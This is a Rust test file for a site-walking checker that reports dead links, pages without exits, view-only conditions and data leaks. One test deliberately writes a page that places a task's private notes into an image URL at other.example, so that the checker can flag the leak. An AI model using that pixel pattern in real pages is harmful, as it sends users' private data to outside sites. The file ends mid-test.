#![cfg(feature = "server")]
//! The walk goes through the pages of a site as each person does. The records of a service come
//! from its rule, and what a person reads of them from the functions of the host. Nothing here
//! opens a socket or a database.
mod projects;
use serde_json::{Value, json};
use std::{fs, path::Path, process::Command};
use tempfile::TempDir;

const KIT: &str = env!("CARGO_BIN_EXE_aivk");

fn asked(root: &Path, args: &[&str]) -> (bool, String) {
    let out = Command::new(KIT).args(args).current_dir(root).output().unwrap();
    let text = String::from_utf8(out.stdout).unwrap() + &String::from_utf8(out.stderr).unwrap();
    (out.status.success(), text)
}

fn walked(root: &Path, more: &[&str]) -> Value {
    let out = Command::new(KIT).args(["walk", "--json"]).args(more).current_dir(root).output().unwrap();
    serde_json::from_slice(&out.stdout).unwrap_or_else(|_| panic!("{out:?}"))
}

/// The code, the rule and the pages of each finding.
fn findings(report: &Value) -> Vec<(String, String)> {
    let all = report["findings"].as_array().unwrap().iter();
    let text = |value: &Value| value.as_str().unwrap().to_owned();
    all.map(|one| (text(&one["code"]), text(&one["message"]))).collect()
}

/// A site without a service. `pages` is the type, `view` its rows, `paths` the contract.
fn site(pages: &str, view: &str, paths: &[&str]) -> TempDir {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path();
    fs::create_dir(root.join("src")).unwrap();
    fs::write(root.join("src/sitemap.aivl"), pages).unwrap();
    let frame = "frame title parts = Html(lang: \"en\", title, head: [], before: [], main: [html.h1(title), html.p(html.a(Home, \"The start\")), ..parts], after: [])\n";
    fs::write(root.join("src/site.aivl"), format!("view!Abort page = case page\n{view}{frame}")).unwrap();
    projects::modules(root, "entry='site'\n[modules.sitemap]\nexports=[]\n[modules.site]\nexports=['view']\nimports=['aiv/html','sitemap']\ncalls=[]\ngrants=['Abort']\n");
    projects::fill(root, "pages/sitemap", &[&["view=site.view"], paths].concat());
    dir
}

const TASKS: &str = r#"view!Abort,Read<task> page = case page
  Home -> Ok(frame("Welcome", html.p(html.a(Desk(Error(Nil)), "Your tasks"))))
  Desk(after) -> after |> task.list desk Ok
  One(key) -> case task.get(key)
    Ok(found) -> found |> one Ok
    Error(Nil) -> Error(Nil)
desk page task.Listed = frame("Your tasks", [rows(page.items), more(page.next)])
rows items = case items
  [] -> html.p("There are no tasks yet.")
  _ -> html.ul(map(items, row))
row found task.Found = html.li(html.a(One(found.key), found.value.title))
more next = case next
  Ok(key) -> html.p(html.a(Desk(Ok(key)), "More"))
  Error(Nil) -> html.p("These are all.")
one found task.Found = found.value.title, [html.p(noted(found.value.notes)), html.p(stated(found.value.status))] |> frame
stated status = case status
  Open -> "It is open."
  Done -> "It is done."
noted notes = case notes
  Ok(text) -> "Notes: " <> text
  Error(Nil) -> "The notes are for the owner."
enter _ = frame("Sign in", html.p("This page is for people of the service."))
frame title parts = Html(lang: "en", title, head: [], before: [], main: [html.h1(title), html.p(html.a(Home, "The start")), ..parts], after: [])
"#;

/// The service that `aivk new` writes, with a list of its tasks and a page for each.
fn service() -> TempDir {
    let dir = tempfile::tempdir().unwrap();
    assert!(asked(dir.path(), &["new", "shop", "--web"]).0);
    let root = &dir.path().join("shop");
    fs::write(root.join("src/sitemap.aivl"), "Page = Home | Desk(after Result(String, Nil)) | One(key task.Key)\n").unwrap();
    fs::write(root.join("src/site.aivl"), TASKS).unwrap();
    projects::fill(root, "web/tasks", &["list=true"]);
    projects::fill(root, "modules/sitemap", &["exports=none", "imports=aiv/store/task"]);
    projects::fill(root, "modules/site", &["exports=view,enter", "imports=aiv/html,aiv/store/task,domain,sitemap", "grants=Abort,Read<task>"]);
    projects::fill(root, "pages/sitemap", &["view=site.view", "sign_in=site.enter", "Home.path=/", "Desk.path=/desk/", "Desk.state=after none", "One.path=/desk/{key}/"]);
    dir
}

#[test]
fn the_example_is_walked_through_without_a_finding() {
    let dir = projects::example("pages");
    let (good, text) = asked(dir.path(), &["walk"]);
    assert!(good, "{text}");
    // The search is sent empty, with a word of its results and with one that nothing has, and it
    // has two links with words of their own.
    assert_eq!(text, "OK · 9 pages of 5 kinds\n");
}

/// What one page alone cannot show, each once.
#[test]
fn two_pages_together_show_what_one_does_not() {
    let paths = ["Home.path=/", "Town.path=/towns/{name}/", "About.path=/about/"];
    let pages = "Page = Home | Town(name String) | About\n";
    let home = |more: &str| format!("  Home -> \"Trips\", [html.p(html.a(Town(\"Lima\"), \"Lima\")), html.p(html.a(Town(\"Cusco\"), \"Cusco\")){more}] |> frame\n");
    let about = "  About -> frame(\"About\", html.p([html.id(\"team\"), html.text(\"We.\")]))\n";
    let right = site(pages, &format!("{}  Town(name) -> frame(name, [])\n{about}", home(", html.p(html.a(html.at(About, \"team\"), \"Us\"))")), &paths);
    let report = walked(right.path(), &[]);
    assert_eq!((&report["ok"], &report["complete"], &report["pages"]), (&json!(true), &json!(true), &json!(4)), "{report}");
    for (more, town, about, code, says) in [
        ("", "frame(\"Town\", name)", about, "Y013", "/towns/Cusco/ and /towns/Lima/ have the title \"Town\", and so has every page of the kind Town."),
        ("", "frame(name, [])", "  About -> frame(\"Trips\", [])\n", "Y013", "/about/ and / have the title \"Trips\""),
        (", html.p(html.a(html.at(About, \"people\"), \"Us\"))", "frame(name, [])", about, "Y003", "The link leads to the part \"people\" of /about/, and that page has no part with this id."),
        ("", "case name\n    \"Lima\" -> frame(name, [])\n    _ -> panic as \"no town\"", about, "Y015", "The view stops in site.view"),
    ] {
        let dir = site(pages, &format!("{}  Town(name) -> {town}\n{about}", home(more)), &paths);
        let report = walked(dir.path(), &[]);
        let found = findings(&report);
        assert!(found.len() == 1 && found[0].0 == code && found[0].1.contains(says), "{report:#}");
    }
}

/// A link to a page that the view does not have, found on the way.
#[test]
fn a_link_that_leads_nowhere_is_a_finding() {
    let view = "  Home -> Ok(frame(\"Home\", html.form(Find(\"\"), finding)))\n  Find(\"\") -> Error(Nil)\n  Find(words) -> Ok(frame(words, []))\nfinding words = [ui.input(words, \"Words\", []), html.submit(\"Find\")]\n";
    let dir = site("Page = Home | Find(words String)\n", view, &["Home.path=/", "Find.path=/find/", "Find.state=words \"all\""]);
    let found = findings(&walked(dir.path(), &[]));
    assert!(found.len() == 1 && found[0].0 == "Y014" && found[0].1.starts_with("/ leads to /find/?words=, and somebody who has not signed in gets no page there"), "{found:?}");
}

/// The same with a link, on a site without a service: `aivk check` and `aivk judge` accept it.
#[test]
fn a_town_that_does_not_exist_is_found_on_the_way() {
    let view = "  Home -> Ok(frame(\"Home\", html.p(html.a(Town(\"Atlantis\"), \"Atlantis\"))))\n  Town(\"Lima\") -> Ok(frame(\"Lima\", []))\n  _ -> Error(Nil)\n";
    let dir = site("Page = Home | Town(name String)\n", view, &["Home.path=/", "Town.path=/towns/{name}/"]);
    for before in ["check", "judge"] {
        assert!(asked(dir.path(), &[before]).0);
    }
    let found = findings(&walked(dir.path(), &[]));
    assert!(found.len() == 1 && found[0].0 == "Y014" && found[0].1.starts_with("/ leads to /towns/Atlantis/"), "{found:?}");
}

/// The notes of a task are for its owner, and the browser of the owner would send them on. `aivk
/// judge` does not have the address of this image, because the data gives it. A check walks too.
#[test]
fn a_private_field_in_the_address_of_an_image_is_a_finding() {
    let dir = service();
    let root = &dir.path().join("shop");
    let notes = "html.p(noted(found.value.notes))";
    projects::edit(root, "src/site.aivl", notes, &format!("{notes}, pixel(found.value.notes)"));
    let pixel = "pixel notes = case notes\n  Ok(text) -> html.p(sent(html.url(\"https://other.example/p.png?n=\" <> text)))\n  Error(Nil) -> html.p(\"None\")\nsent to = case to\n  Ok(address) -> html.img(address, Decoration, [])\n  Error(Nil) -> html.text(\"None\")\n";
    fs::write(root.join("src/site.aivl"), fs::read_to_string(root.join("src/site.aivl")).unwrap() + pixel).unwrap();
    let (good, text) = asked(root, &["judge"]);
    assert!(good, "{text}");
    let (good, text) = asked(root, &["check"]);
    assert!(!good && text.contains("H008 · \"https://other.example/p.png?n="), "{text}");
    let report = walked(root, &[]);
    finds(&report, "H008", &["\"https://other.example/p.png?n=", "is an image of another site", "aivk form pages/sitemap img+=https://other.example"]);
    // Once, however many tasks have such a page.
    assert_eq!(report["findings"].as_array().unwrap().len(), 1, "{report:#}");
}

/// The same in the parts of a field, which the contract does not allow either.
#[test]
fn a_picture_of_another_site_in_a_field_is_a_finding() {
    for (label, choice) in [("pixel(1)", "html.text(\"-\")"), ("[]", "pixel(1)")] {
        let view = &format!("  Home -> frame(\"Home\", html.form(Trips(sort: Date), choosing))\n  Trips(sort) -> frame(shown(sort), [])\nchoosing sort = [html.radios(sort, \"Sort\", [html.label_for(sort, {label}), html.choice(Date, [{choice}, html.text(\"Date\")]), html.choice(Price, \"Price\")], []), html.submit(\"Show\")]\npixel number = case html.url(f\"https://other.example/$number:d.png\")\n  Ok(address) -> html.img(address, Decoration, [])\n  Error(Nil) -> html.text(\"-\")\nshown sort = case sort\n  Date -> \"Date\"\n  Price -> \"Price\"\n");
        let dir = site("Page = Home | Trips(sort Sort)\nSort = Date | Price\n", view, &["Home.path=/", "Trips.path=/trips/", "Trips.state=sort Date"]);
        let found = findings(&walked(dir.path(), &[]));
        assert!(found.len() == 1 && found[0].0 == "H008" && found[0].1.contains("\"https://other.example/1.png\" is an image of another site"), "{found:?}");
    }
}

/// Somebody who comes to such a page can only go back. It can depend on the person.
#[test]
fn a_page_without_a_way_out_is_a_finding() {
    let dir = site("Page = Home | About\n", "  Home -> frame(\"Home\", html.p(html.a(About, \"About\")))\n  About -> Html(lang: \"en\", title: \"About\", head: [], before: [], main: [html.h1(\"About\"), html.p(html.a(About, \"This page\"))], after: [])\n", &["Home.path=/", "About.path=/about/"]);
    let found = findings(&walked(dir.path(), &[]));
    assert!(found.len() == 1 && found[0].0 == "Y017" && found[0].1.starts_with("/about/ has no link to another page, no form and no button for somebody who has not signed in"), "{found:?}");
}

/// One question for each item of a list is too much, and only a full service shows it.
#[test]
fn a_page_that_asks_too_often_is_a_finding() {
    let dir = service();
    let root = &dir.path().join("shop");
    let view = TASKS
        .replace("_ -> html.ul(map(items, row))", "_ -> html.ul([..map(items, asked), ..map(items, row), ..map(items, again)])")
        .replace("row found task.Found", "asked!Read<task> found task.Found = counted(task.list(Ok(found.value.title)), \"First \" <> found.value.title)\nagain found task.Found!Read<task> = counted(task.list(Ok(\"x\" <> found.value.title)), \"Then \" <> found.value.title)\ncounted page task.Listed name = case page.items\n  [] -> html.li(name)\n  [_, ..] -> html.li(\"More than \" <> name)\nrow found task.Found");
    fs::write(root.join("src/site.aivl"), view).unwrap();
    let report = walked(root, &[]);
    let found = findings(&report);
    assert!(found.len() == 1 && found[0].0 == "Y015", "{report:#}");
    assert!(found[0].1.starts_with("The view asks the service more than 32 times for /desk/, so a member gets the page for a failure."), "{found:?}");
}

/// A list without an end takes nothing away from the other pages, and the walk says what it
/// left out. It never says that all is right then.
#[test]
fn a_limit_is_said_and_never_a_pass() {
    let view = "  Home -> \"Home\", [html.p(html.a(Days(1), \"Days\")), html.p(html.a(About, \"About\"))] |> frame\n  Days(from) -> frame(f\"Day $from:d\", html.p(html.a(Days(from + 1), \"The next day\")))\n  About -> frame(\"About\", [])\n";
    let dir = site("Page = Home | Days(from Int) | About\n", view, &["Home.path=/", "Days.path=/days/", "Days.state=from 1", "About.path=/about/"]);
    let (good, text) = asked(dir.path(), &["walk", "--limit", "30"]);
    assert!(good && !text.contains("OK"), "{text}");
    assert_eq!(text, "No finding in 32 pages of 3 kinds\nNot shown · 1 more address of Days past the limit of 30\n");
    let report = walked(dir.path(), &["--limit", "30"]);
    assert_eq!((&report["ok"], &report["complete"]), (&json!(true), &json!(false)));
    assert_eq!(report, walked(dir.path(), &["--limit", "30"]));
}

/// The form of a search goes out once as it stands and once for each other choice.
#[test]
fn a_search_shows_each_of_its_choices() {
    let view = "  Home -> frame(\"Home\", html.form(Trips(sort: Date, open: False), choosing))\n  Trips(sort, open) -> frame(title(sort, open), [])\nchoosing sort open = [ui.select(sort, \"Sort\", [html.option(Date, \"Date\"), html.option(Price, \"Price\"), html.option(Name, \"Name\")], []), ui.checkbox(open, \"Open\", []), html.submit(\"Show\")]\ntitle sort open = case sort, open\n  Date, False -> \"By date\"\n  Date, True -> panic as \"open by date\"\n  Price, _ -> \"By price\"\n  Name, _ -> \"By name\"\n";
    let dir = site("Page = Home | Trips(sort Sort, open Bool)\nSort = Date | Price | Name\n", view, &["Home.path=/", "Trips.path=/trips/", "Trips.state=sort Date, open false"]);
    let report = walked(dir.path(), &[]);
    assert_eq!(report["pages"], 5, "{report:#}");
    let found = findings(&report);
    assert!(found.len() == 1 && found[0].1.contains("/trips/?open=true"), "{found:?}");
}

/// Each role gets what the form of access gives it, and nobody signs in or runs a database.
#[test]
fn each_person_walks_through_the_records_of_a_service() {
    let dir = service();
    let root = &dir.path().join("shop");
    let report = walked(root, &[]);
    assert_eq!((&report["ok"], &report["complete"]), (&json!(true), &json!(true)), "{report:#}");
    assert!(report["records"].as_u64().unwrap() > 20, "{report}");
    let count = |who: &str| report["people"][who].as_u64().unwrap();
    // Somebody who has not signed in sees the start with and without records, and the page for
    // signing in, which is the same one for every page here.
    assert_eq!(count("nobody"), 3);
    assert!(count("member") == count("owner") && count("editor") == count("owner") && count("owner") > 25, "{report}");

    // A fault that only a finished task has, and one that only a member sees.
    let site = root.join("src/site.aivl");
    for (from, to, says) in [
        ("\"It is done.\"", "panic as \"done\"", "The view stops in site.stated"),
        ("\"The notes are for the owner.\"", "panic as \"notes\"", "The view stops in site.noted"),
        ("  [] -> html.p(\"There are no tasks yet.\")\n  _ -> html.ul", "  _ -> html.ul", "html.ul is empty"),
    ] {
        assert!(TASKS.contains(from));
        fs::write(&site, TASKS.replace(from, to)).unwrap();
        let found = findings(&walked(root, &[]));
        assert!(found.len() == 1 && found[0].1.contains(says), "{found:?}");
        if says.ends_with("noted") {
            assert!(found[0].1.contains("so a member gets the page for a failure"), "{found:?}");
        }
    }
    fs::write(&site, TASKS).unwrap();

    // With a public title everybody opens the page of each record, also the one of somebody
    // else, and nobody but the people of the service gets the list.
    projects::fill(root, "access/task", &["title=public"]);
    let stated = "stated status = case status\n  Open -> \"It is open.\"\n  Done -> \"It is done.\"\n";
    let shown = TASKS.replace(", html.p(stated(found.value.status))", "").replace(stated, "");
    fs::write(&site, shown).unwrap();
    let report = walked(root, &[]);
    assert_eq!((&report["ok"], &report["complete"]), (&json!(true), &json!(true)), "{report:#}");
    let records = report["records"].as_u64().unwrap();
    assert_eq!(report["people"]["nobody"], 3 + records);
}

const SAY: &str = "say trouble _ = case trouble\n  Empty -> \"Fill this in.\"\n  NoNumber -> \"Write a number.\"\n  NoDay -> \"Write a day.\"\n  NoChoice -> \"Choose one.\"\n  Stale -> \"Look again.\"\n  SentBefore -> \"Sent before.\"\n  Unknown -> \"Nobody knows.\"\n";

/// The service of `service`, whose page of a task has this in the place of its state.
fn acting(act: &str, offer: &str) -> TempDir {
    let dir = service();
    let root = &dir.path().join("shop");
    let view = TASKS.replace("html.p(stated(found.value.status))", "offer(found.key, found.value.status, found.value.effort)");
    fs::write(root.join("src/asks.aivl"), format!("Act = {act}\n")).unwrap();
    fs::write(root.join("src/site.aivl"), format!("{view}done _ _ _ = html.done(Desk(Error(Nil)), \"Done.\")\nrefused _ _ _ = html.refused(\"No.\")\n{SAY}{offer}")).unwrap();
    projects::fill(root, "modules/asks", &["exports=none", "imports=aiv/store/task,domain"]);
    projects::fill(root, "modules/site", &["exports=view,enter,done,refused,say", "imports=aiv/html,aiv/store/task,asks,domain,sitemap"]);
    let name = act.split('(').next().unwrap();
    projects::fill(root, "acts/asks", &["done=site.done", "refused=site.refused", "say=site.say", &format!("{name}.does=task.change")]);
    dir
}

const FINISH: &str = "Finish(key task.Key, status Status)";
const FINISHING: &str = "finish key status = case status\n  Open -> html.button(Finish(key, status: Done), \"Finish\")\n  Done -> html.p(\"This is done.\")\n";

/// The signature of a form stops whoever sends what no page offered. So the walk asks whether
/// the service would do it without that signature: then only the view knows the condition.
#[test]
fn a_condition_that_stands_only_in_the_view_is_a_finding() {
    let right = acting(FINISH, &format!("offer key status _ = finish(key, status)\n{FINISHING}"));
    let report = walked(&right.path().join("shop"), &[]);
    assert_eq!((&report["ok"], &report["complete"]), (&json!(true), &json!(true)), "{report:#}");

    let hidden = format!("offer key status effort =\n  effort > 5 -> html.p(\"Ask somebody else.\")\n  _ -> finish(key, status)\n{FINISHING}");
    let dir = acting(FINISH, &hidden);
    let root = &dir.path().join("shop");
    let report = walked(root, &[]);
    let found = findings(&report);
    assert!(found.len() == 1 && found[0].0 == "Y018", "{report:#}");
    let says = &found[0].1;
    assert!(says.starts_with("No page offers the owner Finish with status Done for a record that /desk/r0"), "{says}");
    assert!(says.contains(" shows, with status Open and effort 6. The service does it for the owner who asks. The same holds for "), "{says}");
    assert_eq!(report, walked(root, &[]));

    // The same condition in the rule, and the walk has nothing to say.
    let rule = root.join("src/task.aivl");
    let old = fs::read_to_string(&rule).unwrap();
    let from = "Ok(old) -> old.status == Open && ";
    assert!(old.contains(from));
    fs::write(&rule, old.replace(from, "Ok(old) -> old.effort <= 5 && old.status == Open && ")).unwrap();
    let report = walked(root, &[]);
    assert!(findings(&report).is_empty(), "{report:#}");
}

/// A control shows some choices, and somebody can send any of the type.
#[test]
fn a_choice_that_a_control_does_not_show_is_no_limit() {
    let form = |more: &str| format!("offer key status _ = case status\n  Open -> html.form(Move(key, status: Open), moving)\n  Done -> html.p(\"This is done.\")\nmoving _ status = [ui.select(status, \"Status\", [html.option(Open, \"Open\"){more}], []), html.submit(\"Move\")]\n");
    let act = "Move(key task.Key, status Status)";
    let dir = acting(act, &form(""));
    let report = walked(&dir.path().join("shop"), &[]);
    let found = findings(&report);
    assert!(found.len() == 1 && found[0].0 == "Y018", "{report:#}");
    assert!(found[0].1.starts_with("The control of status in the form for Move on /desk/r001/ does not show Done, and the service takes it from the owner."), "{found:?}");
    let dir = acting(act, &form(", html.option(Done, \"Done\")"));
    let report = walked(&dir.path().join("shop"), &[]);
    assert_eq!((&report["ok"], &report["complete"]), (&json!(true), &json!(true)), "{report:#}");
}

/// The walk has no record inside another one, so it cannot ask about an act on it. It says so
/// where a page leaves the act out, and never that all is right.
#[test]
fn an_act_that_the_walk_cannot_ask_about_is_named() {
    let dir = tempfile::tempdir().unwrap();
    let root = &dir.path().join("shop");
    assert!(asked(dir.path(), &["new", "shop", "--records"]).0);
    let site = |form: &str| format!("view!Read<project> page = case page\n  Home -> Ok(frame(\"Projects\", html.p(html.a(Site, \"About\"))))\n  Site -> Ok(frame(\"About\", []))\n  One(key) -> case project.get(key)\n    Ok(found) -> Ok(numbered(found.value.quota, offer(found.key, found.value.quota)))\n    Error(Nil) -> Error(Nil)\noffer key quota = {form}\nadding _ title = [ui.input(title, \"Title\", []), html.submit(\"Add\")]\ndone _ key _ = html.done(One(project.key(key)), \"Added.\")\nrefused _ _ _ = html.refused(\"No.\")\nenter _ = frame(\"Sign in\", [])\nnumbered quota part = frame(f\"Up to $quota:d\", [part])\n{SAY}frame title parts = Html(lang: \"en\", title, head: [], before: [], main: [html.h1(title), html.p(html.a(Home, \"The start\")), ..parts], after: [])\n");
    let always = "html.form(AddTask(project: key, title: _), adding)";
    fs::write(root.join("src/asks.aivl"), "Act = AddTask(project project.Key, title String)\n").unwrap();
    fs::write(root.join("src/sitemap.aivl"), "Page = Home | Site | One(key project.Key)\n").unwrap();
    fs::write(root.join("src/site.aivl"), site(always)).unwrap();
    for (form, values) in [
        ("access/project", &["archived=member", "closes_at=member", "quota=member"][..]),
        ("modules/asks", &["exports=none", "imports=aiv/store/project"]),
        ("modules/sitemap", &["exports=none", "imports=aiv/store/project"]),
        ("modules/site", &["exports=view,done,refused,say,enter", "imports=aiv/html,aiv/store/project,asks,sitemap", "grants=Read<project>"]),
        ("pages/sitemap", &["view=site.view", "sign_in=site.enter", "Home.path=/", "Site.path=/about/", "One.path=/desk/{key}/"]),
        ("acts/asks", &["done=site.done", "refused=site.refused", "say=site.say", "AddTask.does=task.create"]),
    ] {
        projects::fill(root, form, values);
    }
    let report = walked(root, &[]);
    assert_eq!(report["not_shown"], json!([]), "{report:#}");
    let hidden = site(&format!("case quota\n  0 -> html.p(\"This one is full.\")\n  _ -> {always}"));
    fs::write(root.join("src/site.aivl"), hidden).unwrap();
    let report = walked(root, &[]);
    assert_eq!((&report["complete"], &report["not_shown"]), (&json!(false), &json!(["what the service says to AddTask where no page offers it"])), "{report:#}");
}

/// `examples/desk` has every part of a small service with pages, and `just judge-check` walks it
/// too. Its members may change nothing, so the host shows them no form for that.
#[test]
fn the_host_says_who_gets_a_form_in_the_walk_too() {
    let dir = tempfile::tempdir().unwrap();
    let root = &dir.path().join("desk");
    assert!(Command::new("cp").args(["-R", "../../examples/desk"]).arg(root).status().unwrap().success());
    let report = walked(root, &[]);
    assert_eq!((&report["ok"], &report["complete"]), (&json!(true), &json!(true)), "{report:#}");

    // Without a link in the page of an open task, its forms are the only way out.
    let site = root.join("src/site.aivl");
    let source = fs::read_to_string(&site).unwrap();
    let write = |pairs: &[(&str, &str)]| {
        let text = pairs.iter().fold(source.clone(), |text, (from, to)| {
            assert!(text.contains(from), "{from}");
            text.replace(from, to)
        });
        fs::write(&site, text).unwrap();
    };
    let nav = "before: menu";
    let done = "Done -> [html.p(\"This task is done, so nobody can change it.\")]";
    write(&[(nav, "before: []"), (done, "Done -> [html.p(html.a(Home, \"The start\"))]")]);
    let report = walked(root, &[]);
    let found = findings(&report);
    assert!(found.len() == 1 && found[0].0 == "Y017" && found[0].1.contains("for a member, who can only go back"), "{report:#}");
    // The owner gets them, and with a link for the other two nothing is left to say.
    let open = "[change, finishing(";
    write(&[(nav, "before: []"), (done, "Done -> [html.p(html.a(Home, \"The start\"))]"), (open, "[html.p(html.a(Home, \"The start\")), change, finishing(")]);
    let report = walked(root, &[]);
    assert_eq!((&report["ok"], &report["complete"]), (&json!(true), &json!(true)), "{report:#}");

    // A visitor can go on where the form to sign in stands, and a person cannot where only the
    // button to sign out does.
    write(&[(nav, "before: []"), ("\"A desk with tasks\", tasks |> frame Ok", "\"A desk with tasks\", html.p(\"Welcome\") |> frame Ok"), (done, "Done -> [html.p(html.a(Home, \"The start\"))]"), (open, "[html.p(html.a(Home, \"The start\")), change, finishing(")]);
    let report = walked(root, &[]);
    let found = findings(&report);
    assert!(found.len() == 1 && found[0].0 == "Y017" && found[0].1.starts_with("/ has no link") && found[0].1.contains("for a member, who can only go back"), "{report:#}");

    // The view hides from the owner what the rule accepts.
    write(&[("case found.value.status\n  Open ->\n", "case found.value.status\n  Open if found.value.effort > 5 -> [html.p(\"This one takes too long.\")]\n  Open ->\n")]);
    let report = walked(root, &[]);
    let found = findings(&report);
    // The menu of the list still has the other act.
    assert!(found.len() == 1 && found.iter().all(|(code, says)| code == "Y018" && says.contains(" for a record that /desk/r0") && says.contains("offers the owner Change ")), "{report:#}");

    // A button that nobody can press offers nothing.
    write(&[("\"Finish it\")", "[html.disabled(True), html.text(\"Finish it\")])")]);
    let report = walked(root, &[]);
    let found = findings(&report);
    assert!(found.len() == 1 && found[0].0 == "Y016" && found[0].1.starts_with("No page offers Finish to anybody"), "{report:#}");
}

/// A record comes after the one in which it lies, and everybody walks who has other rights than
/// the one before.
#[test]
fn a_service_with_several_kinds_of_record_is_walked_through() {
    let all = ["editor", "member", "newcomer", "nobody", "owner", "person"];
    for (example, people) in [("shop", &all[..]), ("blog", &all), ("wiki", &all[..5])] {
        let report = walked(projects::example(example).path(), &[]);
        assert_eq!((&report["ok"], &report["findings"]), (&json!(true), &json!([])), "{example} {report:#}");
        let own: Vec<_> = report["people"].as_object().unwrap().keys().map(String::as_str).collect();
        assert_eq!(own, people, "{example}");
    }
    let walk = |edits: &[(&str, &str)]| {
        let dir = projects::example("shop");
        for (from, to) in edits {
            projects::edit(dir.path(), "src/site.aivl", from, to);
        }
        findings(&walked(dir.path(), &[]))
    };
    // Only somebody without a cart sees this, while the shop has products.
    let found = walk(&[("[] -> html.button(Start(place), \"Open a cart\")", "[] -> html.ul([])")]);
    assert!(found.iter().any(|(code, _)| code == "Y008"), "{found:?}");
    // An order that the staff cannot send from its page, and the operation would.
    let send = "html.button(Send(found.key), \"Mark as sent\")";
    let sending = "sending key total =\n  total > 5 -> html.p(\"Too much to send.\")\n  _ -> html.button(Send(key), \"Mark as sent\")\nbought line Bought =";
    let found = walk(&[(send, "sending(found.key, found.value.total)"), ("bought line Bought =", sending)]);
    assert!(found.len() == 1 && found[0].0 == "Y018" && found[0].1.starts_with("No page offers an editor Send"), "{found:?}");
}

/// The rule wants an address in every bill, and after an erasure there is one without. The walk has
/// such a bill, so a page that shows it badly is a finding.
#[test]
fn a_page_that_breaks_after_an_erasure_is_a_finding() {
    let dir = projects::example("practice");
    let rule = "main next Bill = next.total > 0 && given(next.address)\ngiven address = case address\n  Ok(text) -> text != \"\"\n  Error(Nil) -> False\n";
    fs::write(dir.path().join("src/bill.aivl"), rule).unwrap();
    let empty = |report: &Value| findings(report).iter().filter(|(code, why)| code == "Y003" && why.contains("has no text")).count();
    assert_eq!(empty(&walked(dir.path(), &[])), 0);
    // The link has only the address now.
    let edits = [("src/site.aivl", "f\"Bill $place:d, $rest\" |> html.a", "said(found.value.address) |> html.a"), ("src/site.aivl", "Error(Nil) -> \"nothing\"", "Error(Nil) -> \"\"")];
    assert_eq!(empty(&changed(dir.path(), &edits, &[])), 1);
    // Without anybody whom the address is about it stays, and the rule is right.
    projects::fill(dir.path(), "access/bill", &["address.about=nobody"]);
    assert_eq!(empty(&walked(dir.path(), &[])), 0);
}

/// Nobody can change a bill any more if its rule wants a field that went with somebody. No page shows that,
/// so the walk says it, and it is no finding. A rule that lets the field be missing, that asks for it only
/// where it was there before, or that never takes a change is quiet.
#[test]
fn a_rule_that_wants_what_an_erasure_takes_is_said() {
    let dir = projects::example("practice");
    let said = |rule: &str| {
        fs::write(dir.path().join("src/bill.aivl"), rule).unwrap();
        let report = walked(dir.path(), &[]);
        assert!(findings(&report).iter().all(|(code, _)| code != "Y021"), "{report}");
        report["after_erasure"].as_array().unwrap().iter().map(|one| one.as_str().unwrap().to_owned()).collect::<Vec<_>>()
    };
    let given = |nothing: &str| format!("given address = case address\n  Ok(text) -> text != \"\"\n  Error(Nil) -> {nothing}\n");
    let wants = |rest: &str, nothing: &str| format!("main next Bill{rest}\n{}", given(nothing));
    assert_eq!(said(&wants(" = next.total > 0 && given(next.address)", "False")),
        ["The rule of bill refuses each change of a record whose address went with somebody, as of one with total 1. Let it accept Error(Nil) there."]);
    assert!(said(&wants(" = next.total > 0 && given(next.address)", "True")).is_empty());
    // With the record from before a rule gives a vote.
    projects::fill(dir.path(), "modules/bill", &["imports+=aiv/tx"]);
    let votes = |later: &str| said(&format!(
        "main _ next Bill prior = case prior\n  Ok(old) -> {later}\n  Error(Nil) -> vote(given(next.address))\nvote good = case good\n  True -> Commit\n  False -> Reject(\"no address\")\nsame next Bill old Bill = next.address == old.address\n{}",
        given("False")
    ));
    assert!(votes("vote(same(next, old) || given(next.address))").is_empty());
    assert!(votes("vote(same(next, old) && False)").is_empty());
    assert_eq!(votes("vote(old != next && given(next.address))").len(), 1);
}

/// If the rule never ends for some bills, nobody knows whether they can still change. An empty list alone
/// would look as if they could.
#[test]
fn a_rule_that_never_ends_says_nothing_about_an_erasure() {
    let dir = projects::example("practice");
    let asked = |rule: &str| {
        fs::write(dir.path().join("src/bill.aivl"), rule).unwrap();
        let report = walked(dir.path(), &[]);
        let said = "whether somebody can still change a bill after an erasure, because its rule did not come to its end";
        let endless = findings(&report).iter().any(|(code, why)| code == "Y015" && why.starts_with("bill.main did not come to its end"));
        assert_eq!(report["after_erasure"], json!([]), "{report:#}");
        (endless, report["not_shown"].as_array().unwrap().iter().any(|one| one == said))
    };
    assert_eq!(asked("main next Bill = until(next.total) > 0\nuntil n Int =\n  n > 1 -> until(n + 1)\n  _ -> n\n"), (true, true));
    assert_eq!(asked("main next Bill = next.total > 0\n"), (false, false));
}

/// The service gives an operation at most 100 records. An order gets the cart, the shop and each
/// product of the cart, so a cart with 99 lines can never be ordered.
#[test]
fn a_rule_that_accepts_more_records_than_an_operation_gets_is_a_finding() {
    let dir = projects::example("shop");
    let root = dir.path();
    assert!(findings(&changed(root, &[("src/cart.aivl", "<= 50", "<= 98")], &[])).is_empty());
    let report = changed(root, &[("src/cart.aivl", "<= 50", "<= 99")], &[]);
    finds(&report, "Y020", &["order.create gets each product that a cart names", "a cart with 99 in lines", "list.length(next.lines) <= 98"]);
}

/// Write these files anew with each pair replaced, and walk.
fn changed(root: &Path, edits: &[(&str, &str, &str)], more: &[&str]) -> Value {
    let mut old = Vec::new();
    for (file, from, to) in edits {
        let path = root.join(file);
        let text = fs::read_to_string(&path).unwrap();
        assert!(text.contains(from), "{from}");
        fs::write(&path, text.replace(from, to)).unwrap();
        old.push((path, text));
    }
    let report = walked(root, more);
    for (path, text) in old.iter().rev() {
        fs::write(path, text).unwrap();
    }
    report
}

/// The only finding has this code, and its text all of these parts.
fn finds(report: &Value, code: &str, parts: &[&str]) {
    let found = findings(report);
    assert!(found.len() == 1 && found[0].0 == code && parts.iter().all(|part| found[0].1.contains(part)), "{parts:?} {report:#}");
}

/// The walk starts at a page without a field, and still knows that a link to it leads nowhere.
/// It does not count a page that nobody gets.
#[test]
fn a_page_that_nobody_gets_is_never_shown() {
    let home = "  Home -> Ok(frame(\"Home\", html.p(html.a(Old, \"Old\"))))\n  Old -> Error(Nil)\n";
    let dir = site("Page = Home | Old\n", home, &["Home.path=/", "Old.path=/old/"]);
    let report = walked(dir.path(), &[]);
    finds(&report, "Y014", &["/ leads to /old/, and somebody who has not signed in gets no page there, because"]);
